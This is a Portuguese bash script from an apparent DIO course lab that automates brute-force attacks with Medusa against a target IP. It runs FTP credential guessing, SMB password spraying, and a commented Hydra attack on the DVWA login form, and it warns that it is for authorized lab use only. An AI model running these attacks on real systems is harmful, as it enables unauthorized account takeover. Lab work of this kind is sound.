#!/usr/bin/env bash
#
# ataque_medusa.sh — Automação dos cenários de força bruta com Medusa
# Projeto DIO — Brute Force com Medusa e Kali Linux
# USO: ./ataque_medusa.sh <IP_DO_ALVO>
# Exemplo: ./ataque_medusa.sh 192.168.88.129
#
# ATENÇÃO: Ambiente de laboratório controlado e AUTORIZADO apenas.
# Uso contra sistemas de terceiros sem autorização é CRIME.
#
set -euo pipefail

if [[ $# -lt 1 ]]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  echo "Exemplo: $0 192.168.88.129"
  exit 1
fi

ALVO="$1"
WL_USERS="wordlists/users.txt"
WL_PASS="wordlists/pass.txt"
WL_SMB_USERS="wordlists/smb_users.txt"
WL_SPRAY="wordlists/senhas_spray.txt"
OUTDIR="images"
mkdir -p "$OUTDIR"

# ------------------------------------------------------------------
# FASE 2 — Força bruta em FTP (porta 21)
# ------------------------------------------------------------------
echo "=============================================="
echo " [*] FASE 2 — Força bruta FTP em $ALVO"
echo "=============================================="
medusa -h "$ALVO" -U "$WL_USERS" -P "$WL_PASS" -M ftp -t 6 -O "$OUTDIR/medusa_ftp.log"
echo "    -> Log salvo em $OUTDIR/medusa_ftp.log"

# ------------------------------------------------------------------
# FASE 3 — Formulário web (DVWA)
# OBS.: O módulo http do Medusa NÃO suporta formulários (gera falsos
# positivos). Para formulários web use o Hydra. Exemplo comentado:
#
# hydra -l admin -P wordlists/pass.txt "$ALVO" \
#   http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
# ------------------------------------------------------------------
echo "[i] FASE 3 (web/DVWA): use Hydra, não Medusa. Veja o README (Fase 3)."

# ------------------------------------------------------------------
# FASE 4 — Password spraying em SMB (smbnt)
# ------------------------------------------------------------------
echo "=============================================="
echo " [*] FASE 4 — Password spraying SMB em $ALVO"
echo "=============================================="
medusa -h "$ALVO" -U "$WL_SMB_USERS" -P "$WL_SPRAY" -M smbnt -t 2 -T 50 -O "$OUTDIR/medusa_smb.log"
echo "    -> Log salvo em $OUTDIR/medusa_smb.log"

echo "=============================================="
echo " [+] Ataques concluídos. Verifique os logs em '$OUTDIR/'."
echo "=============================================="
